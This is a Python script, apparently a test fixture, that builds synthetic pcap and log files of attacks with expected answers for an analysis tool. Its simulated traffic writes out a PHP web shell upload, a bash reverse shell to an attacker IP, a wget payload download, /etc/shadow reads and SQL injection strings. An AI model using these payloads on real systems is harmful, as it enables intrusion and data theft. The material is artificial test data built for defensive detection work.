"""Cevabı bilinen saldırı kayıtları: python3 tests/saldiri_ornekleri.py KLASOR"""
import hashlib
import os
import random
import struct
import sys

from ornekler import ARP, DNS, DNSQR, DNSRR, ICMP, IP, TCP, UDP, Ether, Kayit, Raw

MA, MB, MG = "00:0c:29:aa:11:01", "08:00:27:bb:22:02", "52:54:00:12:35:02"
SAL, KUR = "192.168.56.20", "192.168.56.105"
random.seed(77)
EXE = b"MZ\x90\0\3\0\0\0\4\0\0\0\xff\xff\0\0" + b"\0" * 44 + b"\x80\0\0\0" + b"\0" * 64 + b"PE\0\0" + bytes(random.randrange(256) for _ in range(3000)) + b"http://c2.kotu-site.ru/gate.php\0"


class K(Kayit):
    mac = {SAL: MA, KUR: MB}

    def e(self, a, b):
        return Ether(src=self.mac.get(a, MG), dst=self.mac.get(b, MG))

    def konus(self, src, sp, dst, dp, adim, dt=0.002):
        s, r = random.randrange(1 << 30), random.randrange(1 << 30)
        p = lambda a, b, x, y, f, q, w, v=b"": self.ekle(self.e(a, b) / IP(src=a, dst=b) / TCP(sport=x, dport=y, flags=f, seq=q, ack=w) / Raw(v) if v else self.e(a, b) / IP(src=a, dst=b) / TCP(sport=x, dport=y, flags=f, seq=q, ack=w), dt)
        p(src, dst, sp, dp, "S", s, 0)
        p(dst, src, dp, sp, "SA", r, s + 1)
        s, r = s + 1, r + 1
        p(src, dst, sp, dp, "A", s, r)
        for yon, v in adim:
            v = v if isinstance(v, bytes) else v.encode()
            for i in range(0, len(v), 1400):
                d = v[i:i + 1400]
                if yon == ">":
                    p(src, dst, sp, dp, "PA", s, r, d)
                    s += len(d)
                else:
                    p(dst, src, dp, sp, "PA", r, s, d)
                    r += len(d)

    def web(self, src, dst, yol, cevap=b"ok", kod="200 OK", port=80, host=None, ua="Mozilla/5.0 (Windows NT 10.0; Win64; x64)", govde=None, bas="", dt=0.002):
        self.port += 1
        cevap = cevap if isinstance(cevap, bytes) else cevap.encode()
        g = b"" if govde is None else govde if isinstance(govde, bytes) else govde.encode()
        ist = f"{'GET' if govde is None else 'POST'} {yol} HTTP/1.1\r\nHost: {host or dst}\r\nUser-Agent: {ua}\r\n{bas}" + (f"Content-Length: {len(g)}\r\n" if govde is not None else "") + "\r\n"
        self.konus(src, self.port, dst, port, [(">", ist.encode() + g), ("<", f"HTTP/1.1 {kod}\r\nServer: Apache/2.4.41 (Ubuntu)\r\nContent-Length: {len(cevap)}\r\n\r\n".encode() + cevap)], dt)

    def ad(self, src, ad, ip, sunucu="192.168.56.1", rc=0):
        i = random.randrange(65536)
        q = DNSQR(qname=ad)
        self.ekle(self.e(src, sunucu) / IP(src=src, dst=sunucu) / UDP(sport=50000 + i % 9000, dport=53) / DNS(id=i, rd=1, qd=q), 0.05)
        self.ekle(self.e(sunucu, src) / IP(src=sunucu, dst=src) / UDP(sport=53, dport=50000 + i % 9000) / DNS(id=i, qr=1, ra=1, rcode=rc, qd=q, an=DNSRR(rrname=ad, rdata=ip) if ip else None), 0.02)


def web_saldirisi():
    k = K()
    k.web("192.168.56.33", KUR, "/index.html", "<html>hos geldin</html>" * 20)
    acik = (22, 80, 3306)
    portlar = random.sample(range(1, 1025), 400)
    for p in portlar + [3306] + [q for q in (22, 80) if q not in portlar]:
        k.ekle(k.e(SAL, KUR) / IP(src=SAL, dst=KUR) / TCP(sport=61234, dport=p, flags="S", window=1024, seq=5, options=[("MSS", 1460)]), 0.001)
        k.ekle(k.e(KUR, SAL) / IP(src=KUR, dst=SAL) / TCP(sport=p, dport=61234, flags="SA" if p in acik else "RA", seq=9, ack=6), 0.0004)
        if p in acik:
            k.ekle(k.e(SAL, KUR) / IP(src=SAL, dst=KUR) / TCP(sport=61234, dport=p, flags="R", seq=6), 0.0004)
    for i in range(60):
        k.web(SAL, KUR, f"/dizin{i}", "yok", "404 Not Found", ua="gobuster/3.6")
    k.web(SAL, KUR, "/yonetim/giris.php", "<form>", ua="gobuster/3.6")
    k.web(SAL, KUR, "/urun.php?id=1%27%20UNION%20SELECT%20user,password%20FROM%20users--%20-", "admin:parola123", ua="sqlmap/1.8#stable (https://sqlmap.org)")
    for p in ("1234", "admin", "qwerty", "parola", "123456", "letmein", "dragon"):
        k.web(SAL, KUR, "/yonetim/giris.php", "Hatali parola, tekrar deneyin", govde=f"kullanici=admin&parola={p}")
    k.web(SAL, KUR, "/yonetim/giris.php", "", "302 Found", govde="kullanici=admin&parola=parola123")
    s = b"--SnR\r\nContent-Disposition: form-data; name=\"dosya\"; filename=\"resim.php\"\r\n\r\n<?php system($_GET['cmd']); ?>\r\n--SnR--\r\n"
    k.web(SAL, KUR, "/yonetim/yukle.php", "yuklendi", govde=s, bas="Content-Type: multipart/form-data; boundary=SnR\r\n")
    k.web(SAL, KUR, "/uploads/resim.php?cmd=whoami", "www-data")
    k.web(SAL, KUR, "/uploads/resim.php?cmd=bash+-c+%27bash+-i+%3E%26+/dev/tcp/192.168.56.20/4444+0%3E%261%27", "")
    k.konus(KUR, 51000, SAL, 4444, [(">", "bash: no job control in this shell\nwww-data@sunucu:/var/www$ "), ("<", "id\n"), (">", "uid=33(www-data) gid=33(www-data)\nwww-data@sunucu:/var/www$ "), ("<", "wget http://192.168.56.20:8000/guncelleme.elf -O /tmp/x\n"), (">", "saved\nwww-data@sunucu:/var/www$ "), ("<", "cat /etc/shadow\n"), (">", "root:!:19000\n")])
    elf = b"\x7fELF\2\1\1\0" + bytes(random.randrange(256) for _ in range(2500))
    k.web(KUR, SAL, "/guncelleme.elf", elf, port=8000, host="192.168.56.20:8000", ua="Wget/1.21.2")
    return k.bitir(), {"roller": {SAL: "SALDIRGAN", KUR: "KURBAN"}, "var": [
        "192.168.56.20 (MAC 00:0c:29:aa:11:01", "VMware", "VirtualBox", "AÇIK PORTLAR: 22 (SSH), 80 (HTTP), 3306 (MySQL)", "nmap olabilir", "Gizli sayfa / klasör tarama", "http://192.168.56.105/yonetim/giris.php (200)", "Web saldırısı: SQL injection", "sqlmap/1.8",
        "kullanici=admin&parola=parola123", "resim.php", "Ters bağlantı (reverse shell)", "Komutları gönderen: 192.168.56.20:4444", "Komutların çalıştığı makine: 192.168.56.105:51000", ": cat /etc/shadow", ": whoami",
        "http://192.168.56.20:8000/guncelleme.elf", hashlib.md5(elf).hexdigest(), hashlib.sha256(elf).hexdigest(), "Linux programı (ELF)", "Wget/1.21.2", "Apache/2.4.41 (Ubuntu)"]}


def zararli_indirme():
    k = K()
    kur, dis, c2 = "10.12.7.88", "203.0.113.50", "198.51.100.23"
    k.mac = {kur: "3c:52:82:01:02:03"}
    ops = bytes([53, 1, 3, 12, 15]) + b"DESKTOP-AYSE-PC" + bytes([50, 4, 10, 12, 7, 88, 60, 8]) + b"MSFT 5.0" + b"\xff"
    k.ekle(Ether(src=k.mac[kur], dst="ff:ff:ff:ff:ff:ff") / IP(src="0.0.0.0", dst="255.255.255.255") / UDP(sport=68, dport=67) / Raw(b"\1\1\6\0" + bytes(24) + bytes.fromhex("3c5282010203") + bytes(10) + bytes(192) + b"\x63\x82\x53\x63" + ops))
    k.ad(kur, "www.google.com", "142.250.1.1", "10.12.7.1")
    k.ad(kur, "fatura-odeme.kotu-site.ru", dis, "10.12.7.1")
    k.web(kur, dis, "/belge/2026/Fatura_Aralik.jpg?id=77", EXE, host="fatura-odeme.kotu-site.ru", ua="Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36")
    k.ad(kur, "c2.kotu-site.ru", c2, "10.12.7.1")
    for i in range(12):
        k.z += 60 + random.random()
        k.web(kur, c2, "/gate.php", "bekle", port=8080, host="c2.kotu-site.ru:8080", govde=f"id=AYSE&n={i}", ua="Mozilla/4.0 (compatible; MSIE 7.0)")
    return k.bitir(), {"roller": {kur: "KURBAN", dis: "SALDIRGAN"}, "var": ["DESKTOP-AYSE-PC", "3c:52:82:01:02:03", "http://fatura-odeme.kotu-site.ru/belge/2026/Fatura_Aralik.jpg?id=77", "uzantısı .jpg ama aslında bu", "Windows programı (EXE/DLL)", hashlib.md5(EXE).hexdigest(), hashlib.sha1(EXE).hexdigest(), hashlib.sha256(EXE).hexdigest(),
            "Eşit aralıklarla bağlantı", "198.51.100.23  port 8080", "fatura-odeme.kotu-site.ru  →  203.0.113.50", "Windows 7", "Yaklaşık 61 saniyede bir, 12 kez", "http://c2.kotu-site.ru:8080/gate.php"]}


def ftp_parola():
    k = K()
    adim = [("<", "220 (vsFTPd 3.0.3)\r\n")]
    for p in ("1234", "admin", "ftp", "root", "qwerty", "toor", "pass", "test"):
        adim += [(">", "USER yedek\r\n"), ("<", "331 Please specify the password.\r\n"), (">", f"PASS {p}\r\n"), ("<", "530 Login incorrect.\r\n")]
    k.konus(SAL, 41000, KUR, 21, adim)
    ic = b"ad,maas\nali,100\n" * 20
    k.konus(SAL, 41001, KUR, 21, [("<", "220 (vsFTPd 3.0.3)\r\n"), (">", "USER yedek\r\n"), ("<", "331 Please\r\n"), (">", "PASS galatasaray\r\n"), ("<", "230 Login successful.\r\n"), (">", "PASV\r\n"), ("<", "227 Entering Passive Mode (192,168,56,105,156,65)\r\n"), (">", "RETR maaslar.xls\r\n"), ("<", "150 ok\r\n226 Transfer complete.\r\n")])
    k.konus(SAL, 41002, KUR, 156 * 256 + 65, [("<", ic)])
    for i in range(20):
        k.konus(SAL, 42000 + i, KUR, 22, [("<", "SSH-2.0-OpenSSH_8.2p1 Ubuntu-4\r\n"), (">", "SSH-2.0-libssh2_1.10.0\r\n"), (">", b"\x01\x02" * 200), ("<", b"\x03\x04" * (300 if i != 17 else 4000))])
    return k.bitir(), {"roller": {SAL: "SALDIRGAN", KUR: "KURBAN"}, "var": ["FTP'de parola denemesi", "8 başarısız deneme", "Başarılı giriş: yedek : galatasaray", "maaslar.xls", "ftp://192.168.56.105/maaslar.xls", hashlib.md5(ic).hexdigest(), "vsFTPd 3.0.3", "SSH için çok sayıda bağlantı", "192.168.56.20:42017", "OpenSSH_8.2p1"]}


def ag_icinde():
    k = K()
    gec, kur, kot = "192.168.1.1", "192.168.1.10", "de:ad:be:ef:00:99"
    for i in range(1, 60):
        k.ekle(Ether(src=kot, dst="ff:ff:ff:ff:ff:ff") / ARP(op=1, hwsrc=kot, psrc="192.168.1.66", pdst=f"192.168.1.{i}"), 0.01)
        if i in (1, 10):
            k.ekle(Ether(src=MG if i == 1 else MB, dst=kot) / ARP(op=2, hwsrc=MG if i == 1 else MB, psrc=f"192.168.1.{i}", hwdst=kot, pdst="192.168.1.66"), 0.001)
    for i in range(30):
        k.ekle(Ether(src=kot, dst=MB) / ARP(op=2, hwsrc=kot, psrc=gec, hwdst=MB, pdst=kur), 1)
    for i in range(1200):
        k.ekle(Ether(src=kot, dst=MG) / IP(src=f"{random.randrange(1, 200)}.{random.randrange(256)}.{random.randrange(256)}.{random.randrange(1, 255)}", dst="192.168.1.50") / TCP(sport=random.randrange(1024, 65000), dport=443, flags="S"), 0.0005)
    for i in range(1, 40):
        k.ekle(Ether(src=kot, dst=MG) / IP(src="192.168.1.66", dst=f"192.168.1.{i}") / ICMP(id=1, seq=i) / Raw(b"abcdefgh"), 0.01)
        if i in (1, 10):
            k.ekle(Ether(src=MB, dst=kot) / IP(src=f"192.168.1.{i}", dst="192.168.1.66") / ICMP(type=0, id=1, seq=i) / Raw(b"abcdefgh"), 0.001)
    return k.bitir(), {"roller": {}, "var": ["ARP zehirleme", "MAC de:ad:be:ef:00:99", "192.168.1.1 adresi için 2 farklı MAC", "ARP ile ağda cihaz arama", "SYN seli", "192.168.1.50  port 443", "Ping ile ağda cihaz arama", "Cevap verenler: 192.168.1.1, 192.168.1.10"]}


def web_log():
    s = [f'10.0.0.{random.randrange(20, 60)} - - [27/Dec/2026:10:{i // 60:02d}:{i % 60:02d} +0300] "GET /urun/{random.randrange(30)}.html HTTP/1.1" 200 {random.randrange(900, 4000)} "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"' for i in range(600)]
    a = "45.77.12.9"
    s += [f'{a} - - [27/Dec/2026:10:12:{i % 60:02d} +0300] "GET /{w}{i} HTTP/1.1" 404 196 "-" "Mozilla/5.00 (Nikto/2.1.6)"' for i, w in enumerate(["admin", "yedek", "test"] * 30)]
    s += [f'{a} - - [27/Dec/2026:10:15:01 +0300] "GET /haber.php?id=-1+UNION+SELECT+1,password+FROM+users HTTP/1.1" 200 812 "-" "Mozilla/5.0 (X11; Linux x86_64)"', f'{a} - - [27/Dec/2026:10:16:09 +0300] "POST /admin/upload.php HTTP/1.1" 200 33 "-" "Mozilla/5.0 (X11; Linux x86_64)"',
          f'{a} - - [27/Dec/2026:10:16:40 +0300] "GET /uploads/shell.php?cmd=cat+/etc/passwd HTTP/1.1" 200 1711 "-" "Mozilla/5.0 (X11; Linux x86_64)"']
    return ("\n".join(s) + "\n").encode(), {"log": 1, "roller": {}, "var": ["SALDIRGAN OLABİLECEK IP'LER\n" + "-" * 78 + "\nYalnızca yaptıklarına bakarak söylenmiştir, yanılabilir. Satır numaralarından doğrula.\n\n45.77.12.9", "Nikto/2.1.6", "SQL injection", "27/Dec/2026:10:16:40 +0300", "/uploads/shell.php?cmd=cat /etc/passwd", "691. satır", "/admin/upload.php", "693 istek, 41 farklı IP"]}


def giris_log():
    s = [f"Dec 27 03:{i // 60:02d}:{i % 60:02d} sunucu sshd[{900 + i}]: Failed password for {'invalid user ' if i % 3 else ''}{['root', 'admin', 'test'][i % 3]} from 185.220.101.4 port {40000 + i} ssh2" for i in range(150)]
    s += ["Dec 27 03:02:31 sunucu sshd[1200]: Accepted password for ayse from 10.0.0.7 port 50111 ssh2", "Dec 27 03:02:44 sunucu sshd[1201]: Accepted password for root from 185.220.101.4 port 40999 ssh2", "Dec 27 03:03:10 sunucu useradd[1300]: new user: name=destek, UID=1002, GID=1002, home=/home/destek"]
    return ("\n".join(s) + "\n").encode(), {"log": 1, "roller": {}, "var": ["185.220.101.4   150 başarısız deneme", "GİRMEYİ BAŞARMIŞ: root kullanıcısı, Dec 27 03:02:44 (152. satır)", "new user: name=destek", "Dec 27 03:02:31  ayse  ←  10.0.0.7 port 50111"]}


HEPSI = {"analiz_web_saldirisi": web_saldirisi, "analiz_zararli_indirme": zararli_indirme, "analiz_ftp_parola": ftp_parola, "analiz_ag_icinde": ag_icinde, "analiz_web_log": web_log, "analiz_giris_log": giris_log}


def yaz(klasor):
    os.makedirs(klasor, exist_ok=True)
    c = {}
    for ad, f in HEPSI.items():
        v, b = f()
        y = os.path.join(klasor, ad + (".log" if "log" in b else ".pcap"))
        with open(y, "wb") as h:
            h.write(v)
        c[y] = b
    return c


if __name__ == "__main__":
    assert struct
    print(len(yaz(sys.argv[1])), "örnek hazır")
